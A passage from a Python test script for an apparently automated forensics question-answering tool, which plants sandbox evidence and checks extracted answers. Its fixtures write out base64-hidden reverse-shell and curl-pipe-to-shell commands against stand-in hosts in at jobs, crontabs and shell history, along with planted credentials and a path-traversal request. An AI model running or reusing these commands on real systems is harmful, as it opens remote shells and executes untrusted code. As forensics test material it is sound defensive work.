note = "the secret meeting is at the old mill and the key is under the mat"
eq("the whole hidden message", note, fa.rotation_answer("What is the hidden message?", rot(note)))

# ---- the port and host of a decoded command
def at_job(cmd):
    logfile_at = w("/var/spool/cron/atjobs/a1", f"#!/bin/sh\necho {b64(cmd)} | base64 -d | sh\n")
    return logfile_at
AT = "A job in the at spool decodes a base64 command and runs it. "
for cmd, host, port in (("nc 203.0.113.9 4444 -e /bin/bash", "203.0.113.9", "4444"), ("nc -w 10 drop.example.net 4444", "drop.example.net", "4444"),
                        ("nc -e /bin/bash drop.example.net 4445", "drop.example.net", "4445"), ("bash -i >& /dev/tcp/203.0.113.9/9001 0>&1", "203.0.113.9", "9001"),
                        ("curl -s http://drop.example.net:8080/x | sh", "drop.example.net", "8080")):
    at_job(cmd)
    eq("port of " + cmd, [port], ask(AT + "Which port does it connect to?"))
    eq("port of the decoded command " + cmd, [port], ask(AT + "Which port does the decoded command connect to?"))
    eq("host of " + cmd, [host], ask(AT + "Which host does it connect to?"))
at_job("curl -s http://drop.example.net/x | sh")
eq("no port in the command", [], ask(AT + "Which port does it connect to?"))
eq("the whole command", ["curl -s http://drop.example.net/x | sh"], ask(AT + "What command does it run?"))
shutil.rmtree("/var/spool/cron/atjobs")
eq("a listener's port", [("", "4444"), ("", "4444"), ("", "4444")], [fa.nc_target(c) for c in ("nc -lvp 4444", "nc -l -p 4444 -e /bin/sh", "ncat -lk 0.0.0.0 4444")]
   if hasattr(fa, "nc_target") else None)
w("/home/bob/.bash_history", f"ls\necho {b64('nc 203.0.113.9 4444 -e /bin/bash')} | base64 -d | bash\n")
HIST = "bob's bash history decodes a base64 string and runs it. "
eq("port in a history's decoded command", ["4444"], ask(HIST + "Which port does it connect to?"))
eq("... the whole command", ["nc 203.0.113.9 4444 -e /bin/bash"], ask(HIST + "What command was decoded?"))
eq("... a part it does not have", [], ask(HIST + "Which MQTT topic does it publish to?"))

# ---- saved logins: the field asked for, never the password instead
w("/home/bob/.config/filezilla/recentservers.xml", '<?xml version="1.0"?><FileZilla3><RecentServers><Server><Host>ftp.yard.example</Host><Port>2122</Port>'
  '<User>quill</User><Pass encoding="base64">' + b64("Gr4nite-Kite") + "</Pass></Server></RecentServers></FileZilla3>")
for words, v in (("What is the host name of the last server bob connected to with FileZilla? ( EXAMPLE: ftp.example.com )", "ftp.yard.example"),
                 ("What is the user name saved for the last server in bob's FileZilla?", "quill"), ("Which port does the last server in bob's FileZilla use?", "2122"),
                 ("What password did bob's FileZilla save for the last server?", "Gr4nite-Kite")):
    eq(words, [v], ask(words))
eq("FileZilla, unclear what is asked", [], ask("bob used FileZilla. Tell what is in it."))
w("/home/bob/.netrc", "machine files.far.example\nlogin quill\npassword S4lt-Mill\n")
eq(".netrc: the machine", ["files.far.example"], ask("bob has a .netrc file. What is the name of the remote machine?"))
eq(".netrc: the login", ["quill"], ask("bob has a .netrc file. What login name does it hold?"))
w("/home/bob/.ssh/config", "Host gw\n  HostName gate.north.example\n  User quill\n  RemoteForward 9022 localhost:22\n")
SSH = "bob's ssh config opens a reverse tunnel. "
eq("tunnel: remote port", ["9022"], ask(SSH + "Which port on the remote machine leads back here?"))
eq("tunnel: user", ["quill"], ask(SSH + "As which user does it log in?"))
eq("tunnel: host", ["gate.north.example"], ask(SSH + "Which host does it connect to?"))

# ---- the site a page describes, not the one visited most
os.makedirs("/home/bob/.mozilla/firefox/a.default", exist_ok=True)
con = sqlite3.connect("/home/bob/.mozilla/firefox/a.default/places.sqlite")
con.execute("create table moz_places (id integer primary key, url text, title text)")
con.executemany("insert into moz_places (url, title) values (?, ?)", [(f"https://supplier.example/p{i}", f"Price list page {i}") for i in range(8)] +
                [("https://swapdeck.example.net/item/4411", "Brass valves for sale")])
con.commit(); con.close()
eq("site of one page", ["swapdeck.example.net"], ask("In bob's Firefox history, on which site were the brass valves put up for sale?"))

# ---- zsh history: the command the question means, or none
w("/home/bob/.zsh_history", ": 1772000000:3;ls -la\n: 1772000100:412;tar czf /tmp/p.tgz /srv/finance\n")
ZSH = "bob's zsh history records times. "
eq("how long the packing took", ["412"], ask(ZSH + "How many seconds did it take to pack the archive?"))
eq("when tar was started", ["2026-02-25 06:15:00"], ask(ZSH + "When was the tar command started?"))
eq("no command matches", [], ask(ZSH + "How many seconds did it take to print the poster?"))

# ---- times and paths in the EXAMPLE's form
w("/home/bob/.local/share/Trash/info/plan.ods.trashinfo", "[Trash Info]\nPath=/home/bob/plan.ods\nDeletionDate=2026-05-20T22:14:07\n")
TRASH = "At what time was the plan.ods file moved to bob's Trash? "
for ex, v in (("14:05", "22:14"), ("14:05:33", "22:14:07"), ("2025-01-31 14:05:33", "2026-05-20 22:14:07"), ("2025-01-31", "2026-05-20")):
    eq("Trash time like " + ex, [v], ask(TRASH + f"( EXAMPLE: {ex} )"))
w("/var/spool/cron/crontabs/bob", f"15 3 * * * echo {b64('curl http://drop.example.net/x')} | base64 -d | sh\n")
CRON = "bob's crontab has a line with a base64 encoded command. "
eq("cron time like 04:30", ["03:15"], ask(CRON + "At what time of day (hour and minute) does it run? ( EXAMPLE: 04:30 )"))
eq("cron hour like 4", ["3"], ask(CRON + "At which hour does it run? ( EXAMPLE: 4 )"))
at = 1772000100  # 06:15 UTC on 25 February
w("/home/bob/.bash_history", f"#{at}\ncp /srv/a.ods /mnt/\n#{at + 60}\ntar czf /tmp/p.tgz /srv/b.ods\n")
os.remove("/home/bob/.zsh_history")
eq("history: name of the file", ["a.ods"], ask("In bob's shell history, which file was copied at 06:15 on 25 February?"))
eq("history: full path", ["/srv/a.ods"], ask("In bob's shell history, which file was copied at 06:15 on 25 February? Give the full path. ( EXAMPLE: /srv/data/file.txt )"))
eq("history: the packed file, not tar's letters", ["b.ods"], ask("In bob's shell history, which file was packed at 06:16 on 25 February?"))

# ---- evidence view: a dead link hides nothing, and captures, documents and accounts show what is asked about them
show = lambda q: "\n".join(fa.evidence_lines(q))
w("/etc/nginx/nginx.conf", "worker_processes 2;\n"); w("/etc/nginx/sites-enabled/default", "root /srv/www/shop;\n")
os.symlink("/etc/nginx/sites-available/gone", "/etc/nginx/sites-enabled/gone")
fa.EV_CACHE.clear()
ev = show("What is the document root of the default site served by nginx?")
eq("configuration shown beside a dead link", True, "root /srv/www/shop" in ev and "worker_processes" in ev)
eq("... and the dead link listed", True, "sites-enabled/gone (link to /etc/nginx/sites-available/gone, which does not exist)" in ev)


def packet(src, dst, sp, dp, flags, body=b""):
    ip4 = lambda a: bytes(int(x) for x in a.split("."))
    tcp = struct.pack(">HHIIBBHHH", sp, dp, 1, 1, 0x50, flags, 1024, 0, 0) + body
    return b"\0" * 12 + b"\x08\0" + struct.pack(">BBHHHBBH", 0x45, 0, 20 + len(tcp), 1, 0, 64, 6, 0) + ip4(src) + ip4(dst) + tcp


packets = [packet("10.0.0.5", "10.0.0.9", 50000 + i, 80, 0x18, b"GET /page%d HTTP/1.1\r\nHost: intranet.test\r\n\r\n" % i) for i in range(30)] + \
    [packet("10.0.0.66", "10.0.0.9", 40000, p, 2) for p in range(20, 60)] + \
    [packet("10.0.0.5", "10.0.0.9", 50100, 21, 0x18, b"USER alice\r\n"), packet("10.0.0.5", "10.0.0.9", 50100, 21, 0x18, b"PASS Wh1te-Heron\r\n")]
w("/home/bob/capture.pcap", struct.pack("<IHHiIII", 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1) + b"".join(struct.pack("<IIII", 1, 0, len(p), len(p)) + p for p in packets))
pad = lambda b: b + b"\0" * (-len(b) % 4)
ngblock = lambda kind, b: struct.pack("<II", kind, len(pad(b)) + 12) + pad(b) + struct.pack("<I", len(pad(b)) + 12)
w("/home/bob/capture.pcapng", ngblock(0x0a0d0d0a, struct.pack("<IHHq", 0x1a2b3c4d, 1, 0, -1)) + ngblock(1, struct.pack("<HHI", 1, 0, 0)) +
  b"".join(ngblock(6, struct.pack("<IIIII", 0, 0, 0, len(p), len(p)) + p) for p in packets) + b"\x06\0\0\0\xff")
for f in ("capture.pcap", "capture.pcapng"):
    ev = show(f"What password was sent in the FTP login captured in /home/bob/{f}?")
    eq(f"{f}: the plain-text login", True, "PASS Wh1te-Heron" in ev)
    eq(f"{f}: who scanned the ports", True, "10.0.0.66 tried 40 ports of 10.0.0.9" in ev)
w("/home/bob/broken.pcap", struct.pack("<IHHiIII", 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1) + b"\x01\x02\x03" * 9)
eq("a damaged capture still shows its checksum", True, "sha256 " in show("What is in /home/bob/broken.pcap?"))
with zipfile.ZipFile("/home/bob/plan.docx", "w") as z:
    z.writestr("[Content_Types].xml", "<Types/>")
    z.writestr("docProps/core.xml", "<cp:coreProperties><dc:title>Plan</dc:title><dc:creator>Rhea Colt</dc:creator><cp:lastModifiedBy>M&amp;M</cp:lastModifiedBy></cp:coreProperties>")
ev = show("Who is the author of the document plan.docx?")
eq("author of a document", True, "creator = Rhea Colt" in ev and "lastModifiedBy = M&M" in ev)

run("useradd", "-m", "-c", "Alice Zephyrine", "-s", "/bin/bash", "-e", "2027-03-04", "alice"); run("usermod", "-aG", "divers", "alice")
subprocess.run(["chpasswd"], input="alice:Quiet-Harbour-9\n", text=True, capture_output=True)
ev = show("What is the login shell of the account alice?")
eq("account facts: shell, name, groups, expiry", True, all(x in ev for x in ("shell /bin/bash", "Alice Zephyrine", "member of: divers", "Mar 04, 2027")))
eq("... never the hash", False, "$y$" in ev or "$6$" in ev)
logfile("auth.log", "Dec 20 10:00:00 pc sudo:    carol : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/sbin/useradd -m mallory\nDec 20 10:00:01 pc sshd[9]: Connection closed\n")
w("/var/log/auth.log.1.gz", "Dec 20 09:00:00 pc userdel[700]: delete user 'oldtom'\n")
ev = show("Which user account was deleted on December 20?")
eq("log lines of account changes, rotated too", True, "delete user 'oldtom'" in ev and "useradd -m mallory" in ev and "Connection closed" not in ev)

# ---- the same subjects asked in other words
A = "".join
logfile("auth.log", A(f"Dec  1 10:00:0{i} pc sshd[5{i}]: Failed password for invalid user admin from 203.0.113.7 port 5{i} ssh2\n" for i in range(5)) +
        A(f"Dec  1 11:00:0{i} pc sshd[6{i}]: Failed password for bob from 198.51.100.4 port 6{i} ssh2\n" for i in range(3)) +
        "Dec  1 11:01:00 pc sshd[70]: Accepted password for bob from 198.51.100.4 port 77 ssh2\n"
        "Dec  1 12:01:00 pc sshd[71]: Accepted password for carol from 192.168.1.20 port 77 ssh2\n")
w("/var/log/auth.log.1", "Nov 30 09:00:00 pc sshd[9]: Failed password for root from 45.0.0.9 port 1 ssh2\n")
eq("failures of an account that does not exist here", ["5"], ask("How many failed login attempts for the invalid user admin are in the auth log?"))
eq("failures of accounts that do not exist", ["5"], ask("How many failed login attempts were there for users that do not exist?"))
eq("failures in the one log file the question names", ["8"], ask("How many failed login attempts are in /var/log/auth.log?"))
eq("... and in the older one", ["1"], ask("How many failed login attempts are in /var/log/auth.log.1?"))
eq("failures before the attacker got in", ["3"], ask("How many failed logins were there before the attacker logged in?"))
eq("a number is not answered with an address", [], ask("How many failed login attempts came from the IP address 192.0.2.99?"))
eq("... nor the number of addresses", [], ask("How many different IP addresses had failed login attempts?"))
eq("who failed and never got in", ["203.0.113.7"], ask("What is the IP address of the attacker who failed to guess a password and never got in?"))
eq("who failed first and then got in", ["198.51.100.4"], ask("Which IP address made failed login attempts and eventually succeeded?"))

for f in [f for d in ("apache2", "nginx", "httpd", "apache24") for f in glob.glob(f"/var/log/{d}/*")]:
    os.remove(f)
row = '{} - - [01/Dec/2026:10:00:00 +0000] "GET {} HTTP/1.1" {} 12 "-" "x"\n'.format
w("/var/log/apache2/access.log", row("203.0.113.9", "/index.html", 200) * 9 + row("203.0.113.98", "/none", 404) * 7 + row("203.0.113.99", "/login", 401) * 6 +
  row("203.0.113.55", "/backup/site.sql", 200) + row("203.0.113.66", "/a/..%2f..%2fetc/passwd", 200))
eq("web log: most failed logins is not the busiest client", ["203.0.113.99"], ask("In the Apache access log, which IP address made the most failed login attempts?"))
eq("web log: most requests for missing pages", ["203.0.113.98"], ask("In the Apache access log, which IP address asked the most for pages that do not exist?"))
eq("web log: a backup somebody misses was still downloaded", ["203.0.113.55"], ask("In the Apache access log, which IP address downloaded the missing database backup?"))
eq("web log: most attacks is no number of requests", [], ask("In the Apache access log, which IP address sent the most attacks?"))
eq("web log: the address before the log", ["203.0.113.9"], ask("Which IP address made the most requests in the Apache access log?"))
eq("web log: the address of a path traversal", ["203.0.113.66"], ask("In the web server access log, which IP address attempted a directory traversal attack?"))

run("useradd", "-m", "-u", "1500", "erin"); run("groupadd", "painters"); run("usermod", "-aG", "painters", "erin")
eq("number of members", ["1"], ask("How many users are in the painters group?"))
eq("members without the one the question knows", [], ask("Besides erin, which user is in the painters group?"))
eq("the group beside an account's own is not its own", [], ask("What is the GID of the group erin belongs to besides her own?"))
eq("user name from the UID", ["erin"], ask("What is the username of the account with UID 1500?"))
real_getpwall = pwd.getpwall
pwd.getpwall = lambda: [p for p in real_getpwall() if p.pw_uid or p.pw_name == "root"]
eq("no other account with UID 0: root is not the other one", [], ask("Is there another user with UID 0? What is the user name?"))
pwd.getpwall = real_getpwall

w("/srv/pages/www.site.test/index.html", "x"); os.chown("/srv/pages/www.site.test", 1500, 1500)
w("/srv/pages/list.csv", "x"); os.chown("/srv/pages/list.csv", 1500, 1500)
eq("owner of a folder named beside its folder", ["erin"], ask("Who owns the folder 'www.site.test' in /srv/pages?"))
eq("name of the file an account owns", ["list.csv"], ask("What is the name of the file owned by erin in /srv/pages?") if not os.remove("/srv/pages/www.site.test/index.html") else None)
eq("folder an account owns", ["/srv/pages/www.site.test"], ask("Which directory in /srv/pages is owned by erin?"))
eq("where a file is, not whose", ["/srv/pages/list.csv"], ask("Where is the file list.csv that erin owns?"))
eq("number of files is no folder", [], ask("How many MP3 files are in the hidden directory?"))
eq("owner of files is no folder", [], ask("Which user owns the folder with the MP3 files?"))
eq("checksum of the shadow file itself", [hashlib.sha256(open("/etc/shadow", "rb").read()).hexdigest()], ask("What is the SHA256 hash of /etc/shadow?"))
eq("... but not for a password hash in it", [], ask("What is the password hash of bob in /etc/shadow?"))
os.symlink("/bin/bash", "/usr/local/bin/backup-tool")
eq("a planted link is not its target's package", [], ask("Which package does /usr/local/bin/backup-tool belong to?"))
eq("... and counts as no package's file", False, fa.is_pkg_path("/usr/local/bin/backup-tool"))
eq("the shift of a cipher is not its text", [], ask("What shift was used in the Caesar cipher 'Khoor wkhuh, phhw ph dw qrrq'?"))
eq("a key that is encoded is the text", ["secret-key-1"], ask("Decode the hidden key 'c2VjcmV0LWtleS0x' that was left in a file. What is the key?"))
eq("the kind of encoding is not its text", [], ask("What type of encoding was used for the encoded string 'aGVsbG8gdGhlcmU='?"))

for f in glob.glob("/var/log/apt/history.log*"):
    os.remove(f)
w("/var/log/apt/history.log", "\nStart-Date: 2026-12-01  10:00:00\nCommandline: apt-get install nmap\nRequested-By: erin (1500)\nInstall: nmap:amd64 (7.93-1)\nEnd-Date: 2026-12-01  10:00:05\n\n")
eq("package installed by somebody 'who' is not listed", ["nmap"], ask("The apt history shows a package installed by a user who is not on the staff list. Which package?"))
eq("... who installed it", [], ask("The apt history shows that a package was installed. Who installed it?"))
w("/home/erin/.netrc", "machine ftp.outside.example.net login ebrown password s3cret\n")
eq(".netrc: the name it signs in with", ["ebrown"], ask("erin's .netrc signs in to a server. Under what name does it sign in?"))

real_listeners = fa.listeners
fa.listeners = lambda: [("5555", "python3", "/usr/bin/python3 /opt/srv.py", "1"), ("31337", "nc", "nc -l 31337", "2"), ("80", "apache2", "/usr/sbin/apache2", "3")]
eq("port of the script the question names", ["5555"], ask("What port does the script srv.py listen on?"))
eq("... another program's port is not a stopped script's", [], ask("What port does the script gone.py listen on?"))
fa.listeners = lambda: [("31337", "nc", "nc -l 31337", "2"), ("80", "apache2", "/usr/sbin/apache2", "3")]
eq("something odd on the web server is not the web server", ["31337"], ask("An attacker left something listening on the web server. On which port?"))
eq("hash of a listening program is not its name", [], ask("What is the sha256 hash of the program listening on port 31337?"))
fa.listeners = real_listeners

# ---- a write that fails half-way (a full disk) leaves the question as it was, and the next one is still answered
import resource
kinds, fa.KINDS = fa.KINDS, [(r"menu", lambda q: (["tea " * 200], "test"))]
q5, q6 = question(5, "Which menu?"), question(6, "Which other menu?")
before = open(q5, "rb").read()
limit = resource.getrlimit(resource.RLIMIT_FSIZE)
resource.setrlimit(resource.RLIMIT_FSIZE, (len(before) + 9, limit[1]))
rc, out = run_main([q5], apply=True)
resource.setrlimit(resource.RLIMIT_FSIZE, limit)
eq("a failed write puts the question back", (0, before, True), (rc, open(q5, "rb").read(), "could not be written" in out))
fa.KINDS = [(r"other", lambda q: (["tea"], "test")), (r"menu", lambda q: (["\ud83d"], "test"))]
rc, out = run_main([q5, q6], apply=True)
eq("an answer that no file can hold does not end the run", (0, before, "tea"), (rc, open(q5, "rb").read(), answer_in(q6)))
fa.KINDS = kinds

print(f"{passed} passed, {failed} failed")
sys.exit(1 if failed else 0)
PY
